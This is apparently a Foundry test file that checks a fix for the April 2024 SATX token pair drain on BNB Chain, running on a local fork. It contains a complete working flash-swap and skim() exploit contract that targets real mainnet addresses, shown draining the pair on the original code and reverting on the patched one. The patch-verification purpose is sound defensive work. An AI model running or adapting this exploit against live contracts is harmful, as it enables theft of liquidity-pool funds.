// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the SATX (Apr 2024) pair drain.
//
// The fix (patch/fix.diff): in SATX._transfer, the `bot` branch (SATX leaving the pair
// while no WBNB moved, e.g. pair.skim()) sends `amount` to _tokenOwner and now returns.
// Before, it fell through and the pair paid `amount` a second time (fee + transfer to the
// recipient), which is how skim() emptied the pair's SATX reserve.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-04-SATX_exp --match-path test/SATX_patch.sol -vv

IERC20 constant SATX_TOKEN = IERC20(0xFd80a436dA2F4f4C42a5dBFA397064CfEB7D9508);
IWBNB constant WBNB_TOKEN = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
IPancakePair constant PAIR = IPancakePair(0x927d7adF1Bcee0Fa1da868d2d43417Ca7c6577D4); // token0 WBNB, token1 SATX
IPancakePair constant PAIR_WBNB_CAKE = IPancakePair(0x0eD7e52944161450477ee417DE9Cd3a859b14fD0);
IPancakeRouter constant ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
address constant TOKEN_OWNER = 0xaB75f5fF781c57C1D2492bA412E1a468bBF62F01; // SATX._tokenOwner (from the trace)

/// The DeFiHackLabs attack from test/SATX_exp.sol (testExploit + pancakeCall), moved into
/// its own contract so it can run against both versions. Logic and constants unchanged.
contract SATXAttacker {
    function run() external payable {
        WBNB_TOKEN.deposit{value: msg.value}();
        SATX_TOKEN.approve(address(ROUTER), type(uint256).max);
        WBNB_TOKEN.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB_TOKEN);
        path[1] = address(SATX_TOKEN);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            1_000_000_000_000_000, 0, path, address(this), type(uint256).max
        );
        uint256 satxAmount = SATX_TOKEN.balanceOf(address(this));
        ROUTER.addLiquidity(
            address(WBNB_TOKEN), address(SATX_TOKEN), 1_000_000_000_000_000, satxAmount, 0, 0, address(this), type(uint256).max
        );
        PAIR_WBNB_CAKE.swap(0, 60_000_000_000_000_000_000, address(this), bytes("1"));

        uint256 wbnbAmount = WBNB_TOKEN.balanceOf(address(this));
        WBNB_TOKEN.withdraw(wbnbAmount);
    }

    function pancakeCall(address, uint256, uint256, bytes calldata data) external {
        if (msg.sender == address(PAIR_WBNB_CAKE)) {
            uint256 satxAmount = SATX_TOKEN.balanceOf(address(PAIR));
            PAIR.swap(100_000_000_000_000, satxAmount / 2, address(this), data);

            uint256 satxAmount1 = SATX_TOKEN.balanceOf(address(this));
            SATX_TOKEN.transfer(address(PAIR), satxAmount1);
            PAIR.skim(address(this));
            PAIR.sync();
            WBNB_TOKEN.transfer(address(PAIR), 100_000_000_000_000);
            uint256 satxAmount2 = SATX_TOKEN.balanceOf(address(this));
            address[] memory path = new address[](2);
            path[0] = address(SATX_TOKEN);
            path[1] = address(WBNB_TOKEN);
            ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                satxAmount2, 0, path, address(this), type(uint256).max
            );
            WBNB_TOKEN.transfer(address(PAIR_WBNB_CAKE), 60_150_600_000_000_000_000);
        } else if (msg.sender == address(PAIR)) {
            WBNB_TOKEN.transfer(address(PAIR), 52_000_000_000_000_000_000);
        }
    }

    receive() external payable {}
}

contract SATXPatchTest is Test {
    uint256 constant SEED = 0.9 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xfd80a436da2f4f4c42a5dbfa397064cfeb7d9508.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_914_434 - 1);
        vm.label(address(SATX_TOKEN), "SATX");
        vm.label(address(WBNB_TOKEN), "WBNB");
        vm.label(address(PAIR), "pair_WBNB_SATX");
        vm.label(address(PAIR_WBNB_CAKE), "pair_WBNB_CAKE");
        vm.label(address(ROUTER), "PancakeSwap Router");
    }

    function _applyPatch() internal {
        vm.etch(address(SATX_TOKEN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint256 wbnb, uint256 satx) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        return (r0, r1);
    }

    /// Control: on the original code the attack drains the pair's WBNB.
    function test_vulnerable_exploitDrainsPair() public {
        (uint256 wbnbBefore,) = _reserves();
        SATXAttacker attacker = new SATXAttacker();
        vm.deal(address(this), SEED);
        attacker.run{value: SEED}();
        (uint256 wbnbAfter,) = _reserves();
        emit log_named_decimal_uint("vulnerable: attacker BNB (seed 0.9)", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB reserve before", wbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB reserve after", wbnbAfter, 18);
        assertGt(address(attacker).balance, SEED + 45 ether, "vulnerable SATX: attacker profits");
        assertLt(wbnbAfter, 2 ether, "vulnerable SATX: pair WBNB drained");
    }

    /// The same attack against the patched SATX reverts; the pair keeps its reserves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 wbnbBefore, uint256 satxBefore) = _reserves();
        uint256 pairWbnbBalBefore = WBNB_TOKEN.balanceOf(address(PAIR));
        SATXAttacker attacker = new SATXAttacker();
        vm.deal(address(this), SEED);
        vm.expectRevert(bytes("Pancake: INSUFFICIENT_OUTPUT_AMOUNT"));
        attacker.run{value: SEED}();
        (uint256 wbnbAfter, uint256 satxAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker BNB", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: pair WBNB reserve after", wbnbAfter, 18);
        assertEq(address(attacker).balance, 0, "attacker gains nothing");
        assertEq(wbnbAfter, wbnbBefore, "pair WBNB reserve unchanged");
        assertEq(satxAfter, satxBefore, "pair SATX reserve unchanged");
        assertEq(WBNB_TOKEN.balanceOf(address(PAIR)), pairWbnbBalBefore, "pair WBNB balance unchanged");
    }

    /// The decisive step in isolation: after the same setup (swap + sell-back), skim() on the
    /// patched token debits the pair once. The surplus goes to _tokenOwner, the attacker gets
    /// no SATX, and the pair's SATX reserve does not collapse.
    function test_patched_skimDebitsPairOnce() public {
        _applyPatch();
        // Put a SATX surplus on the pair the honest way: a holder sends SATX to it.
        address alice = makeAddr("alice");
        _buy(alice, 1 ether);
        uint256 aliceSatx = SATX_TOKEN.balanceOf(alice);
        vm.prank(alice);
        SATX_TOKEN.transfer(address(PAIR), aliceSatx);

        uint256 pairBal = SATX_TOKEN.balanceOf(address(PAIR));
        (, uint256 satxReserve) = _reserves();
        uint256 surplus = pairBal - satxReserve;
        uint256 ownerBefore = SATX_TOKEN.balanceOf(TOKEN_OWNER);
        address skimmer = makeAddr("skimmer");

        PAIR.skim(skimmer);

        emit log_named_decimal_uint("skim surplus (SATX)", surplus, 10);
        assertEq(SATX_TOKEN.balanceOf(skimmer), 0, "bot outflow is redirected, not paid to the skimmer");
        assertEq(SATX_TOKEN.balanceOf(TOKEN_OWNER) - ownerBefore, surplus, "_tokenOwner receives the surplus once");
        assertEq(SATX_TOKEN.balanceOf(address(PAIR)), satxReserve, "pair keeps exactly its reserve");
    }

    /// Normal trading still works on the patched token: buy and sell through the router.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address bob = makeAddr("bob");
        _buy(bob, 1 ether);
        uint256 bobSatx = SATX_TOKEN.balanceOf(bob);
        emit log_named_decimal_uint("bob bought SATX", bobSatx, 10);
        assertGt(bobSatx, 0, "buy delivers SATX");

        address[] memory path = new address[](2);
        path[0] = address(SATX_TOKEN);
        path[1] = address(WBNB_TOKEN);
        vm.startPrank(bob);
        SATX_TOKEN.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(bobSatx, 0, path, bob, type(uint256).max);
        vm.stopPrank();
        uint256 bobWbnb = WBNB_TOKEN.balanceOf(bob);
        emit log_named_decimal_uint("bob sold back for WBNB", bobWbnb, 18);
        assertGt(bobWbnb, 0.9 ether, "sell returns WBNB (minus fees and the pool burn)");
        assertLt(bobWbnb, 1 ether, "round trip costs fees");
    }

    function _buy(address who, uint256 wbnbIn) internal {
        vm.deal(who, wbnbIn);
        address[] memory path = new address[](2);
        path[0] = address(WBNB_TOKEN);
        path[1] = address(SATX_TOKEN);
        vm.startPrank(who);
        WBNB_TOKEN.deposit{value: wbnbIn}();
        WBNB_TOKEN.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(wbnbIn, 0, path, who, type(uint256).max);
        vm.stopPrank();
    }
}
